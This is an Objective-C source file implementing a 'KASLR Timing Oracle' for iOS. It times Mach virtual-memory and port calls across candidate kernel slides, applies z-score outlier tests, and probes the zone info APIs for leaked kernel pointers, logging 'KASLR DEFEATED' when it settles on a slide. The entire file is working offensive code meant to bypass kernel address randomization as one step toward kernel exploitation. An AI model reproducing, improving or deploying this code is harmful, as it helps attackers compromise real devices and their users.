#import <Foundation/Foundation.h>
#import <mach/mach.h>
#import <mach/mach_time.h>
#import <mach/vm_map.h>
#import <mach/host_info.h>
#import <mach/mach_error.h>
#import <sys/sysctl.h>
#import <pthread.h>
#import <math.h>

#include "kaslr_timing_oracle.h"
#include "crash_guard.h"
#include "sptm_compat.h"

extern kern_return_t mach_vm_read_overwrite(vm_map_t target,
    mach_vm_address_t address, mach_vm_size_t size,
    mach_vm_address_t data, mach_vm_size_t *outsize);

extern kern_return_t mach_vm_region(vm_map_t target,
    mach_vm_address_t *address, mach_vm_size_t *size,
    vm_region_flavor_t flavor, vm_region_info_t info,
    mach_msg_type_number_t *infoCnt, mach_port_t *object_name);

#import <dlfcn.h>

typedef kern_return_t (*zone_info_fn_t)(host_t,
    mach_zone_name_t **, mach_msg_type_number_t *,
    mach_zone_info_t **, mach_msg_type_number_t *);

#define TOLOG(r, fmt, ...) do { \
    SPTM_LOG("[TIMING] " fmt, ##__VA_ARGS__); \
    if ((r)->logbuf_len < TIMING_LOG_SIZE - 1) { \
        int _n = snprintf((r)->logbuf + (r)->logbuf_len, \
                          TIMING_LOG_SIZE - (size_t)(r)->logbuf_len, \
                          "[TIMING] " fmt "\n", ##__VA_ARGS__); \
        if (_n > 0) { \
            int _avail = (int)(TIMING_LOG_SIZE - 1 - (size_t)(r)->logbuf_len); \
            (r)->logbuf_len += (_n < _avail) ? _n : _avail; \
        } \
    } \
} while (0)

#pragma mark - High-resolution timing

static mach_timebase_info_data_t g_timebase = {0};

static void init_timebase(void) {
    if (g_timebase.denom == 0)
        mach_timebase_info(&g_timebase);
}

static inline uint64_t ticks_to_ns(uint64_t ticks) {
    return ticks * g_timebase.numer / g_timebase.denom;
}

static inline uint64_t now_ticks(void) {
    return mach_absolute_time();
}

#pragma mark - Kernel address constants

#define KERNEL_BASE_UNSLID   0xFFFFFFF007004000ULL
#define KERNEL_SLIDE_ALIGN   0x4000ULL
#define KERNEL_SLIDE_MAX     0x200000000ULL
#define KERNEL_SLIDE_STEP    0x200000ULL

#pragma mark - Timing probes

#define COARSE_SAMPLES         6000
#define CONFIRM_SAMPLES        6000
#define WARMUP_ROUNDS          30
#define CONFIRM_Z_THRESH       4.5
#define TOP_N_CONFIRM          8
#define ORACLE_MAX_RETRIES     3

typedef double (*timing_probe_fn_t)(uint64_t addr, int samples,
                                     double *out_median, double *out_stddev);
static const char *g_probe_names[] = {
    "vm_read", "vm_protect", "vm_region", "port_ctx"
};

static int compare_u64(const void *a, const void *b) {
    uint64_t va = *(const uint64_t *)a;
    uint64_t vb = *(const uint64_t *)b;
    return (va > vb) - (va < vb);
}

static double measure_vm_read_timing(uint64_t addr, int samples, double *out_median,
                                      double *out_stddev) {
    uint64_t timings[1024];
    if (samples > 1024) samples = 1024;
    uint8_t dummy[16];
    mach_vm_size_t out_size = 0;

    for (int i = 0; i < WARMUP_ROUNDS; i++) {
        mach_vm_read_overwrite(mach_task_self(), addr, 1,
                               (mach_vm_address_t)dummy, &out_size);
    }

    for (int i = 0; i < samples; i++) {
        uint64_t t0 = now_ticks();
        mach_vm_read_overwrite(mach_task_self(), addr, 1,
                               (mach_vm_address_t)dummy, &out_size);
        uint64_t t1 = now_ticks();
        timings[i] = t1 - t0;
    }

    qsort(timings, (size_t)samples, sizeof(uint64_t), compare_u64);

    int trim = samples / 10;
    double sum = 0;
    int count = samples - 2 * trim;
    for (int i = trim; i < samples - trim; i++)
        sum += (double)ticks_to_ns(timings[i]);
    double avg = sum / count;

    *out_median = (double)ticks_to_ns(timings[samples / 2]);

    double var = 0;
    for (int i = trim; i < samples - trim; i++) {
        double d = (double)ticks_to_ns(timings[i]) - avg;
        var += d * d;
    }
    *out_stddev = sqrt(var / count);

    return avg;
}

static double measure_vm_protect_timing(uint64_t addr, int samples,
                                         double *out_median, double *out_stddev) {
    uint64_t timings[1024];
    if (samples > 1024) samples = 1024;

    for (int i = 0; i < WARMUP_ROUNDS; i++) {
        vm_protect(mach_task_self(), (vm_address_t)addr, 0x4000, FALSE, VM_PROT_READ);
    }

    for (int i = 0; i < samples; i++) {
        uint64_t t0 = now_ticks();
        vm_protect(mach_task_self(), (vm_address_t)addr, 0x4000, FALSE, VM_PROT_READ);
        uint64_t t1 = now_ticks();
        timings[i] = t1 - t0;
    }

    qsort(timings, (size_t)samples, sizeof(uint64_t), compare_u64);

    int trim = samples / 10;
    double sum = 0;
    int count = samples - 2 * trim;
    for (int i = trim; i < samples - trim; i++)
        sum += (double)ticks_to_ns(timings[i]);
    double avg = sum / count;

    *out_median = (double)ticks_to_ns(timings[samples / 2]);

    double var = 0;
    for (int i = trim; i < samples - trim; i++) {
        double d = (double)ticks_to_ns(timings[i]) - avg;
        var += d * d;
    }
    *out_stddev = sqrt(var / count);

    return avg;
}

static double measure_vm_region_timing(uint64_t addr, int samples,
                                        double *out_median, double *out_stddev) {
    uint64_t timings[1024];
    if (samples > 1024) samples = 1024;

    for (int i = 0; i < WARMUP_ROUNDS; i++) {
        mach_vm_address_t a = addr;
        mach_vm_size_t sz = 0;
        vm_region_basic_info_data_64_t info;
        mach_msg_type_number_t cnt = VM_REGION_BASIC_INFO_COUNT_64;
        mach_port_t obj = MACH_PORT_NULL;
        mach_vm_region(mach_task_self(), &a, &sz, VM_REGION_BASIC_INFO_64,
                       (vm_region_info_t)&info, &cnt, &obj);
    }

    for (int i = 0; i < samples; i++) {
        mach_vm_address_t a = addr;
        mach_vm_size_t sz = 0;
        vm_region_basic_info_data_64_t info;
        mach_msg_type_number_t cnt = VM_REGION_BASIC_INFO_COUNT_64;
        mach_port_t obj = MACH_PORT_NULL;

        uint64_t t0 = now_ticks();
        mach_vm_region(mach_task_self(), &a, &sz, VM_REGION_BASIC_INFO_64,
                       (vm_region_info_t)&info, &cnt, &obj);
        uint64_t t1 = now_ticks();
        timings[i] = t1 - t0;
    }

    qsort(timings, (size_t)samples, sizeof(uint64_t), compare_u64);

    int trim = samples / 10;
    double sum = 0;
    int count = samples - 2 * trim;
    for (int i = trim; i < samples - trim; i++)
        sum += (double)ticks_to_ns(timings[i]);
    double avg = sum / count;

    *out_median = (double)ticks_to_ns(timings[samples / 2]);

    double var = 0;
    for (int i = trim; i < samples - trim; i++) {
        double d = (double)ticks_to_ns(timings[i]) - avg;
        var += d * d;
    }
    *out_stddev = sqrt(var / count);

    return avg;
}

static double measure_mach_port_timing(uint64_t addr, int samples,
                                        double *out_median, double *out_stddev) {
    uint64_t timings[1024];
    if (samples > 1024) samples = 1024;

    mach_port_t port = MACH_PORT_NULL;
    mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &port);
    mach_port_insert_right(mach_task_self(), port, port, MACH_MSG_TYPE_MAKE_SEND);

    for (int i = 0; i < WARMUP_ROUNDS; i++) {
        mach_port_set_context(mach_task_self(), port, (mach_port_context_t)addr);
        mach_port_context_t ctx = 0;
        mach_port_get_context(mach_task_self(), port, &ctx);
    }

    for (int i = 0; i < samples; i++) {
        mach_port_set_context(mach_task_self(), port, (mach_port_context_t)addr);
        mach_port_context_t ctx = 0;
        uint64_t t0 = now_ticks();
        mach_port_get_context(mach_task_self(), port, &ctx);
        uint64_t t1 = now_ticks();
        timings[i] = t1 - t0;
    }

    mach_port_deallocate(mach_task_self(), port);

    qsort(timings, (size_t)samples, sizeof(uint64_t), compare_u64);

    int trim = samples / 10;
    double sum = 0;
    int count = samples - 2 * trim;
    for (int i = trim; i < samples - trim; i++)
        sum += (double)ticks_to_ns(timings[i]);
    double avg = sum / count;

    *out_median = (double)ticks_to_ns(timings[samples / 2]);

    double var = 0;
    for (int i = trim; i < samples - trim; i++) {
        double d = (double)ticks_to_ns(timings[i]) - avg;
        var += d * d;
    }
    *out_stddev = sqrt(var / count);

    return avg;
}

static timing_probe_fn_t g_probe_fns[] = {
    measure_vm_read_timing,
    measure_vm_protect_timing,
    measure_vm_region_timing,
    measure_mach_port_timing,
};

#pragma mark - Zone info probe

static bool probe_zone_info(timing_oracle_result_t *r) {
    TOLOG(r, "[ZONE] mach_zone_info / host_zone_info probe...");

    const char *fn_names[] = { "mach_zone_info", "host_zone_info", NULL };

    for (int fn_idx = 0; fn_names[fn_idx]; fn_idx++) {
        zone_info_fn_t fn = (zone_info_fn_t)dlsym(RTLD_DEFAULT, fn_names[fn_idx]);
        if (!fn) {
            TOLOG(r, "  %s: not available (dlsym NULL)", fn_names[fn_idx]);
            continue;
        }

        mach_zone_name_t *names = NULL;
        mach_msg_type_number_t namesCnt = 0;
        mach_zone_info_t *info = NULL;
        mach_msg_type_number_t infoCnt = 0;

        kern_return_t kr = fn(mach_host_self(), &names, &namesCnt, &info, &infoCnt);
        if (kr != KERN_SUCCESS) {
            TOLOG(r, "  %s: 0x%x (%s)", fn_names[fn_idx], kr,
                  mach_error_string(kr));
            continue;
        }

        TOLOG(r, "  %s: %u zones", fn_names[fn_idx], namesCnt);
        for (mach_msg_type_number_t i = 0; i < namesCnt && i < 10; i++) {
            TOLOG(r, "    zone[%u]: '%s' cur=%llu max=%llu elem=%llu",
                  i, names[i].mzn_name,
                  (unsigned long long)info[i].mzi_cur_size,
                  (unsigned long long)info[i].mzi_max_size,
                  (unsigned long long)info[i].mzi_elem_size);

            if (info[i].mzi_cur_size > 0xFFFFFFF000000000ULL) {
                TOLOG(r, "  ★ KPTR in zone cur_size: 0x%llx",
                      (unsigned long long)info[i].mzi_cur_size);
            }
        }

        vm_deallocate(mach_task_self(), (vm_address_t)names,
                       namesCnt * sizeof(*names));
        vm_deallocate(mach_task_self(), (vm_address_t)info,
                       infoCnt * sizeof(*info));
        return false;
    }

    TOLOG(r, "  no zone info API available");
    return false;
}

#pragma mark - Statistical analysis

static void analyze_candidates(timing_oracle_result_t *r,
                                timing_candidate_t *cands, int count,
                                const char *method) {
    if (count < 3) return;

    double sum = 0;
    for (int i = 0; i < count; i++)
        sum += cands[i].avg_ns;
    double mean = sum / count;

    double var = 0;
    for (int i = 0; i < count; i++) {
        double d = cands[i].avg_ns - mean;
        var += d * d;
    }
    double sd = sqrt(var / count);

    if (sd < 1.0) {
        TOLOG(r, "  %s: σ=%.1f ns (too flat — no signal)", method, sd);
        return;
    }

    TOLOG(r, "  %s: μ=%.1f ns  σ=%.1f ns", method, mean, sd);

    for (int i = 0; i < count; i++) {
        cands[i].z_score = (cands[i].avg_ns - mean) / sd;
    }

    int best_idx = -1;
    double best_z = 0;
    for (int i = 0; i < count; i++) {
        double az = fabs(cands[i].z_score);
        if (az > best_z) {
            best_z = az;
            best_idx = i;
        }
    }

    if (best_idx >= 0 && best_z >= 2.5) {
        timing_candidate_t *c = &cands[best_idx];
        TOLOG(r, "  ★ OUTLIER at slide=0x%llx (z=%.2f, avg=%.1f ns, σ=%.1f)",
              (unsigned long long)c->slide, c->z_score, c->avg_ns, c->stddev_ns);

        r->outliers_found++;

        if (best_z > fabs(r->best.z_score)) {
            r->best = *c;
            strlcpy(r->method, method, sizeof(r->method));
        }

        if (best_z >= 4.0) {
            TOLOG(r, "  ★★ HIGH-CONFIDENCE outlier (z=%.2f ≥ 4.0)", best_z);
            uint64_t slide = c->slide;
            if ((slide & (KERNEL_SLIDE_ALIGN - 1)) == 0 &&
                slide < KERNEL_SLIDE_MAX) {
                r->kernel_slide = slide;
                r->kernel_base = KERNEL_BASE_UNSLID + slide;
                r->kaslr_defeated = true;
                TOLOG(r, "  ★★★ KASLR DEFEATED: slide=0x%llx base=0x%llx",
                      (unsigned long long)slide,
                      (unsigned long long)r->kernel_base);
            }
        }
    } else {
        TOLOG(r, "  %s: no significant outlier (max |z|=%.2f)", method, best_z);
    }
}

#pragma mark - Master entry (single attempt)

static uint64_t oracle_single_attempt(timing_oracle_result_t *r, int attempt) {
    init_timebase();

    int n_slides = (int)(KERNEL_SLIDE_MAX / KERNEL_SLIDE_STEP);
    if (n_slides > TIMING_MAX_CANDIDATES) n_slides = TIMING_MAX_CANDIDATES;

    uint64_t slides[TIMING_MAX_CANDIDATES];
    for (int i = 0; i < n_slides; i++)
        slides[i] = (uint64_t)i * KERNEL_SLIDE_STEP;

    TOLOG(r, "--- attempt %d/%d: %d slides × 4 probes ---",
          attempt, ORACLE_MAX_RETRIES, n_slides);

    if (attempt == 1) {
        TOLOG(r, "--- Probe 0: zone info ---");
        probe_zone_info(r);
        if (r->kaslr_defeated) return r->kernel_slide;
    }

    // ── Coarse scan: 4 probes, track per-candidate best z ──
    double best_z_per_cand[TIMING_MAX_CANDIDATES];
    memset(best_z_per_cand, 0, sizeof(best_z_per_cand));

    for (int p = 0; p < 4; p++) {
        timing_candidate_t cands[TIMING_MAX_CANDIDATES];
        for (int i = 0; i < n_slides; i++) {
            uint64_t addr = KERNEL_BASE_UNSLID + slides[i];
            double median = 0, stddev = 0;
            double avg = g_probe_fns[p](addr, COARSE_SAMPLES, &median, &stddev);
            cands[i] = (timing_candidate_t){
                .slide = slides[i], .addr = addr,
                .avg_ns = avg, .median_ns = median,
                .stddev_ns = stddev, .samples = COARSE_SAMPLES,
            };
            r->candidates_tested++;
        }

        double sum = 0;
        for (int i = 0; i < n_slides; i++) sum += cands[i].avg_ns;
        double mean = sum / n_slides;
        double var = 0;
        for (int i = 0; i < n_slides; i++) {
            double d = cands[i].avg_ns - mean;
            var += d * d;
        }
        double sd = sqrt(var / n_slides);

        if (sd < 1.0) {
            TOLOG(r, "  coarse[%s]: σ=%.1f (flat)", g_probe_names[p], sd);
            continue;
        }

        TOLOG(r, "  coarse[%s]: μ=%.1f σ=%.1f", g_probe_names[p], mean, sd);

        double best_cz = 0;
        int best_ci = -1;
        for (int i = 0; i < n_slides; i++) {
            double z = fabs((cands[i].avg_ns - mean) / sd);
            cands[i].z_score = z;
            if (z > best_cz) { best_cz = z; best_ci = i; }
            if (z > best_z_per_cand[i]) best_z_per_cand[i] = z;
        }

        if (best_ci >= 0 && best_cz >= 4.0) {
            uint64_t slide = cands[best_ci].slide;
            if ((slide & (KERNEL_SLIDE_ALIGN - 1)) == 0 &&
                slide < KERNEL_SLIDE_MAX) {
                r->kernel_slide = slide;
                r->kernel_base = KERNEL_BASE_UNSLID + slide;
                r->kaslr_defeated = true;
                r->best = cands[best_ci];
                strlcpy(r->method, g_probe_names[p], sizeof(r->method));
                TOLOG(r, "  ★★★ INSTANT WIN: slide=0x%llx z=%.2f via %s",
                      (unsigned long long)slide, best_cz, g_probe_names[p]);
                return r->kernel_slide;
            }
        }

        TOLOG(r, "  coarse[%s]: max z=%.2f at slide=0x%llx",
              g_probe_names[p], best_cz,
              (unsigned long long)(best_ci >= 0 ? cands[best_ci].slide : 0));

        r->outliers_found += (best_cz >= 2.0) ? 1 : 0;
        if (best_ci >= 0 && best_cz > fabs(r->best.z_score)) {
            r->best = cands[best_ci];
            strlcpy(r->method, g_probe_names[p], sizeof(r->method));
        }
    }

    // ── Confirmation: ALL 64 candidates × 4 probes (n=64 for robust stats) ──
    TOLOG(r, "--- CONFIRM: all %d candidates × 4 probes × %d samples ---",
          n_slides, CONFIRM_SAMPLES);

    // Log top 5 coarse candidates for diagnostics
    {
        typedef struct { int idx; double z; } ranked_t;
        ranked_t ranked[TIMING_MAX_CANDIDATES];
        for (int i = 0; i < n_slides; i++) {
            ranked[i].idx = i;
            ranked[i].z = best_z_per_cand[i];
        }
        for (int i = 0; i < n_slides - 1 && i < 5; i++) {
            for (int j = i + 1; j < n_slides; j++) {
                if (ranked[j].z > ranked[i].z) {
                    ranked_t tmp = ranked[i];
                    ranked[i] = ranked[j];
                    ranked[j] = tmp;
                }
            }
            TOLOG(r, "  coarse top[%d]: slide=0x%llx z=%.2f",
                  i, (unsigned long long)slides[ranked[i].idx], ranked[i].z);
        }
    }

    double gbz = 0;
    uint64_t gbs = 0;
    int gbp = -1;

    for (int p = 0; p < 4 && !r->kaslr_defeated; p++) {
        timing_candidate_t conf[TIMING_MAX_CANDIDATES];
        for (int i = 0; i < n_slides; i++) {
            uint64_t addr = KERNEL_BASE_UNSLID + slides[i];
            double median = 0, stddev = 0;
            double avg = g_probe_fns[p](addr, CONFIRM_SAMPLES, &median, &stddev);
            conf[i] = (timing_candidate_t){
                .slide = slides[i], .addr = addr,
                .avg_ns = avg, .median_ns = median,
                .stddev_ns = stddev, .samples = CONFIRM_SAMPLES,
            };
        }

        double csum = 0;
        for (int i = 0; i < n_slides; i++) csum += conf[i].avg_ns;
        double cmean = csum / n_slides;
        double cvar = 0;
        for (int i = 0; i < n_slides; i++) {
            double d = conf[i].avg_ns - cmean;
            cvar += d * d;
        }
        double csd = sqrt(cvar / n_slides);
        if (csd < 1.0) {
            TOLOG(r, "  confirm[%s]: flat (σ=%.1f)", g_probe_names[p], csd);
            continue;
        }

        int bci = -1;
        double bcz = 0;
        for (int i = 0; i < n_slides; i++) {
            double z = fabs((conf[i].avg_ns - cmean) / csd);
            if (z > bcz) { bcz = z; bci = i; }
        }

        if (bci < 0) continue;

        TOLOG(r, "  confirm[%s]: best slide=0x%llx z=%.2f (μ=%.1f σ=%.1f n=%d)",
              g_probe_names[p], (unsigned long long)conf[bci].slide,
              bcz, cmean, csd, n_slides);

        if (bcz >= 4.0) {
            uint64_t slide = conf[bci].slide;
            if ((slide & (KERNEL_SLIDE_ALIGN - 1)) == 0 &&
                slide < KERNEL_SLIDE_MAX) {
                r->kernel_slide = slide;
                r->kernel_base = KERNEL_BASE_UNSLID + slide;
                r->kaslr_defeated = true;
                r->best = conf[bci];
                r->best.z_score = bcz;
                strlcpy(r->method, g_probe_names[p], sizeof(r->method));
                TOLOG(r, "  ★★★ CONFIRMED (z≥4): slide=0x%llx base=0x%llx",
                      (unsigned long long)slide,
                      (unsigned long long)r->kernel_base);
            }
        }
        if (bcz > gbz) { gbz = bcz; gbs = conf[bci].slide; gbp = p; }
    }

    if (!r->kaslr_defeated && gbz >= CONFIRM_Z_THRESH && gbp >= 0) {
        if ((gbs & (KERNEL_SLIDE_ALIGN - 1)) == 0 && gbs < KERNEL_SLIDE_MAX) {
            r->kernel_slide = gbs;
            r->kernel_base = KERNEL_BASE_UNSLID + gbs;
            r->kaslr_defeated = true;
            r->best.slide = gbs;
            r->best.z_score = gbz;
            strlcpy(r->method, g_probe_names[gbp], sizeof(r->method));
            TOLOG(r, "  ★★★ CONFIRMED (z≥%.1f): slide=0x%llx base=0x%llx z=%.2f",
                  CONFIRM_Z_THRESH,
                  (unsigned long long)gbs,
                  (unsigned long long)r->kernel_base, gbz);
        }
    }
    if (!r->kaslr_defeated) {
        TOLOG(r, "  NOT confirmed: global best z=%.2f (need %.1f)",
              gbz, CONFIRM_Z_THRESH);
    }

    return 0;
}

#pragma mark - Public entry (retry wrapper)

uint64_t kaslr_probe_timing_oracle(timing_oracle_result_t *r) {
    memset(r, 0, sizeof(*r));
    init_timebase();

    TOLOG(r, "╔═══════════════════════════════════════════════╗");
    TOLOG(r, "║  KASLR Timing Oracle v4 — iOS 27.0.1        ║");
    TOLOG(r, "║  Coarse(%d) → Confirm top %d × 4p(%d)      ║",
          COARSE_SAMPLES, TOP_N_CONFIRM, CONFIRM_SAMPLES);
    TOLOG(r, "║  Retry up to %d attempts                     ║",
          ORACLE_MAX_RETRIES);
    TOLOG(r, "╚═══════════════════════════════════════════════╝");
    TOLOG(r, "timebase: %u/%u", g_timebase.numer, g_timebase.denom);

    for (int attempt = 1; attempt <= ORACLE_MAX_RETRIES; attempt++) {
        oracle_single_attempt(r, attempt);

        if (r->kaslr_defeated) {
            TOLOG(r, "═══════════════════════════════════════════");
            TOLOG(r, "  ★★★ KASLR DEFEATED on attempt %d", attempt);
            TOLOG(r, "  slide=0x%llx base=0x%llx z=%.2f via %s",
                  (unsigned long long)r->kernel_slide,
                  (unsigned long long)r->kernel_base,
                  r->best.z_score, r->method);
            TOLOG(r, "═══════════════════════════════════════════");
            return r->kernel_slide;
        }

        if (attempt < ORACLE_MAX_RETRIES) {
            TOLOG(r, "  attempt %d failed — retrying (usleep 50ms)...", attempt);
            usleep(50000);
        }
    }

    TOLOG(r, "═══════════════════════════════════════════");
    TOLOG(r, "  candidates tested: %d", r->candidates_tested);
    TOLOG(r, "  outliers found: %d", r->outliers_found);
    if (r->outliers_found > 0) {
        TOLOG(r, "  best: slide=0x%llx z=%.2f via %s (not confirmed)",
              (unsigned long long)r->best.slide, r->best.z_score, r->method);
    } else {
        TOLOG(r, "  no timing signal after %d attempts", ORACLE_MAX_RETRIES);
    }
    TOLOG(r, "═══════════════════════════════════════════");

    return 0;
}
